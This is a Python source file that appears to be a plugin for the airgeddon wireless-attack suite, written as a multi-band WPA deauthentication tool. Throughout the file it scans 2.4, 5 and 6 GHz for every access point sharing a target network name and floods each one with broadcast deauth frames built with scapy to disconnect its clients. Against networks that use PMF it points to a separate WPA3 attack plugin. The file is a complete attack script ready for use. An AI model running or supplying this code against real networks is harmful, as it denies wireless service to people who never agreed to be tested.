#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
Multi-band WPA deauth - airgeddon plugin engine
================================================================================
Original work by skinnypuppy. Derived in concept from airgeddon's deauth flow.

Deauthenticates clients from EVERY AP sharing the target ESSID across the
2.4 GHz, 5 GHz and 6 GHz bands by channel-hopping and broadcasting deauth
frames per band. Single-interface friendly (channel hopping); works with
multiple interfaces too.

NOTES
- Clients roam between bands (band steering), so deauthing one band only
  pushes them to the next one - this plugin hits every band the ESSID is on.
- WPA3/SAE and 6 GHz networks require PMF (802.11w): protected management
  frames cause unencrypted deauth frames to be dropped by those clients.
  Against PMF-required targets deauth has little effect - pair this plugin
  with the WPA3-SAE Formal Attacks plugin instead.
================================================================================
"""
import os
import random
import signal
import subprocess
import sys
import time

try:
    from scapy.all import Dot11, Dot11Deauth, RadioTap, conf, sniff
except ImportError:
    print("scapy is required: pip install scapy (or distro package python3-scapy)")
    sys.exit(1)

SHUTDOWN_FLAG = False
DWELL_TIME = 3.0          # seconds to deauth per channel before hopping
BURST_SIZE = 32           # deauth frames per burst per channel

STRINGS = {
    "banner": {
        "ENGLISH": "Multi-band WPA deauth (skinnypuppy) - hits every AP sharing the ESSID across 2.4/5/6 GHz",
        "SPANISH": "Desautenticaci\u00f3n multi-banda WPA (skinnypuppy) - golpea cada AP que comparte el ESSID en 2.4/5/6 GHz",
    },
    "scanning": {
        "ENGLISH": "Scanning all bands for APs sharing ESSID",
        "SPANISH": "Escaneando todas las bandas en busca de AP con ese ESSID",
    },
    "found": {
        "ENGLISH": "Targets found",
        "SPANISH": "Objetivos encontrados",
    },
    "none": {
        "ENGLISH": "No other APs sharing this ESSID were found - single-channel deauth only",
        "SPANISH": "No se encontraron otros AP que compartan este ESSID - solo desautenticaci\u00f3n de canal \u00fanico",
    },
    "pmf_warn": {
        "ENGLISH": "WARNING: target advertises PMF (MFP-required). Deauth frames will be dropped by PMF clients (WPA3/6 GHz). Use the WPA3-SAE Formal Attacks plugin instead.",
        "SPANISH": "ADVERTENCIA: el objetivo anuncia PMF (MFP-requerido). Los marcos de desautenticaci\u00f3n ser\u00e1n descartados por clientes PMF (WPA3/6 GHz). Use el plugin WPA3-SAE Formal Attacks en su lugar.",
    },
    "running": {
        "ENGLISH": "Running multi-band deauth",
        "SPANISH": "Ejecutando desautenticaci\u00f3n multi-banda",
    },
    "hop": {
        "ENGLISH": "Hopping to channel",
        "SPANISH": "Saltando al canal",
    },
    "exit": {
        "ENGLISH": "Exiting.",
        "SPANISH": "Saliendo.",
    },
}


def tr(key):
    lang = sys.argv[3] if len(sys.argv) > 3 else "ENGLISH"
    return STRINGS.get(key, {}).get(lang, STRINGS.get(key, {}).get("ENGLISH", key))


def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def handle_sigterm(_sig, _frame):
    global SHUTDOWN_FLAG
    SHUTDOWN_FLAG = True


signal.signal(signal.SIGTERM, handle_sigterm)
signal.signal(signal.SIGINT, handle_sigterm)


def detect_band(channel: int) -> str:
    if channel <= 14:
        return "2.4GHz"
    if channel <= 177:
        return "5GHz"
    return "6GHz"


def channel_to_freq(channel: int, band: str) -> int:
    if band == "2.4GHz":
        return 2484 if channel == 14 else 2407 + (channel * 5)
    if band == "5GHz":
        return 5000 + (channel * 5)
    if band == "6GHz":
        return 5935 if channel == 2 else 5950 + (channel * 5)
    raise ValueError(f"Unsupported band: {band}")


def set_channel(interface: str, channel: int, band: str) -> bool:
    subprocess.run(['ip', 'link', 'set', interface, 'up'], capture_output=True)
    time.sleep(0.1)
    try:
        freq = channel_to_freq(channel, band)
        res = subprocess.run(['iw', 'dev', interface, 'set', 'freq', str(freq)],
                             capture_output=True, text=True, timeout=2)
        if res.returncode == 0:
            time.sleep(0.15)
            return True
        info = subprocess.run(['iw', 'dev', interface, 'info'], capture_output=True, text=True, timeout=2)
        phy_num = next((line.strip().split()[1] for line in info.stdout.splitlines()
                        if line.strip().startswith('wiphy')), None)
        if phy_num is not None:
            res_ch = subprocess.run(['iw', 'phy', f'phy{phy_num}', 'set', 'channel', str(channel)],
                                    capture_output=True, timeout=2)
            if res_ch.returncode == 0:
                time.sleep(0.15)
                return True
    except Exception as e:
        log(f"[CHANNEL] Setup failed on {interface} ({band}, Ch {channel}): {e}")
    return False


def open_l2_socket(interface: str, dry_run: bool = False):
    if dry_run:
        return None
    try:
        sock = conf.L2socket(iface=interface)
        try:
            sock.outs.settimeout(0.05)
        except Exception:
            pass
        return sock
    except Exception as e:
        log(f"[SOCKET] Could not open L2socket on {interface}: {e}")
        return None


def close_l2_socket(sock):
    if sock is not None:
        try:
            sock.close()
        except Exception:
            pass


def safe_send(pkt, sock, interface: str, dry_run: bool = False):
    if dry_run:
        return sock
    if sock is None:
        sock = open_l2_socket(interface, dry_run)
    if sock is not None:
        try:
            sock.send(pkt)
        except Exception:
            close_l2_socket(sock)
            sock = open_l2_socket(interface, dry_run)
    return sock


def send_burst(packet_list: list, sock, interface: str, dry_run: bool = False):
    if not packet_list or dry_run:
        return sock
    if sock is None:
        sock = open_l2_socket(interface, dry_run)
        if sock is None:
            return None
    for p in packet_list:
        try:
            sock.send(p)
        except Exception:
            close_l2_socket(sock)
            sock = open_l2_socket(interface, dry_run)
            if sock is None:
                return None
    return sock


def parse_csv_targets(csv_path: str, essid: str):
    """Parse airodump-ng CSV output: BSSID, channel, ESSID, privacy, cipher, auth, ... PMF hint via RSN not available here."""
    targets = []
    try:
        with open(csv_path, "r", errors="replace") as f:
            lines = f.readlines()
    except FileNotFoundError:
        return targets
    in_stations = False
    for line in lines:
        line = line.strip()
        if line.startswith("Station MAC"):
            in_stations = True
            continue
        if in_stations:
            continue
        if line.startswith("BSSID"):
            continue  # header line
        fields = [c.strip() for c in line.split(",")]
        if len(fields) < 14:
            continue
        bssid = fields[0].strip()
        channel = fields[3].strip()
        essid_field = fields[13].strip()
        if not channel or not channel.isdigit():
            continue
        if essid_field != essid.strip():
            continue
        targets.append((bssid, int(channel)))
    return targets


def scan_essid_targets(interface: str, essid: str, dry_run: bool = False):
    """Quick full-band airodump-ng scan collecting every AP sharing the ESSID."""
    if dry_run:
        return []
    outbase = "/tmp/kilo/mbd_scan"
    csv_path = f"{outbase}-01.csv"
    for suf in ("-01.csv", "-01.cap", "-01.kismet.csv", "-01.kismet.netxml"):
        try:
            os.remove(outbase + suf)
        except FileNotFoundError:
            pass
    log(tr("scanning"))
    try:
        subprocess.run(['airodump-ng', '--band', 'abg', '--write', outbase,
                        '--output-format', 'csv', interface],
                       capture_output=True, timeout=15)
    except subprocess.TimeoutExpired:
        pass  # expected: airodump runs until killed; CSV already written
    targets = parse_csv_targets(csv_path, essid)
    # de-duplicate
    seen = set()
    uniq = []
    for t in targets:
        if t not in seen:
            seen.add(t)
            uniq.append(t)
    return uniq


def build_deauth(bssid: str) -> list:
    pkt = (
        RadioTap() /
        Dot11(type=0, subtype=12, addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid) /
        Dot11Deauth(reason=7)
    )
    return [pkt] * BURST_SIZE


def run_deauth_loop(interface: str, targets: list, dry_run: bool = False):
    """Cycle through target channels broadcasting deauth frames."""
    log(tr("running"))
    if not targets:
        log(tr("none"))
        targets = [("UNKNOWN", None)]
    sock = open_l2_socket(interface, dry_run)
    idx = 0
    total_sent = 0
    try:
        while not SHUTDOWN_FLAG:
            bssid, channel = targets[idx % len(targets)]
            if channel is not None:
                band = detect_band(channel)
                set_channel(interface, channel, band)
                log(f"{tr('hop')} {channel} ({band}) - targeting {bssid}")
            else:
                log(f"Single channel deauth targeting {bssid}")
            packets = build_deauth(bssid)
            sock = send_burst(packets, sock, interface, dry_run)
            total_sent += BURST_SIZE
            log(f"Sent {BURST_SIZE} deauth frames (total {total_sent})")
            idx += 1
            time.sleep(DWELL_TIME)
    except KeyboardInterrupt:
        log("Interrupted")
    finally:
        close_l2_socket(sock)
        log(f"[STOP] {interface} worker exited cleanly (total {total_sent} deauth frames sent)")


def main():
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <essid> <interface> <language> [bssid:channel[,...]]")
        sys.exit(1)

    essid = sys.argv[1]
    interface = sys.argv[2]
    dry_run = os.environ.get("WFA_DRY_RUN", "0") == "1"
    targets = []

    lang = sys.argv[3] if len(sys.argv) > 3 else "ENGLISH"

    extra = sys.argv[4:] if len(sys.argv) > 4 else []
    for item in extra:
        if ":" in item:
            bssid, channel = item.rsplit(":", 1)
            targets.append((bssid.strip(), int(channel.strip())))

    sys.argv = [sys.argv[0], essid, interface, lang]

    print("=" * 80)
    print(tr("banner"))
    print("=" * 80)
    print(f"ESSID: {essid} | Interface: {interface}"
          f"{' | DRY-RUN (no frames sent)' if dry_run else ''}")
    print()

    if not targets:
        targets = scan_essid_targets(interface, essid, dry_run)
        print(tr("found"))
        for bssid, channel in targets:
            band = detect_band(channel)
            print(f"  {bssid} - Ch {channel} ({band})")
        print()

    run_deauth_loop(interface, targets, dry_run)


if __name__ == "__main__":
    main()
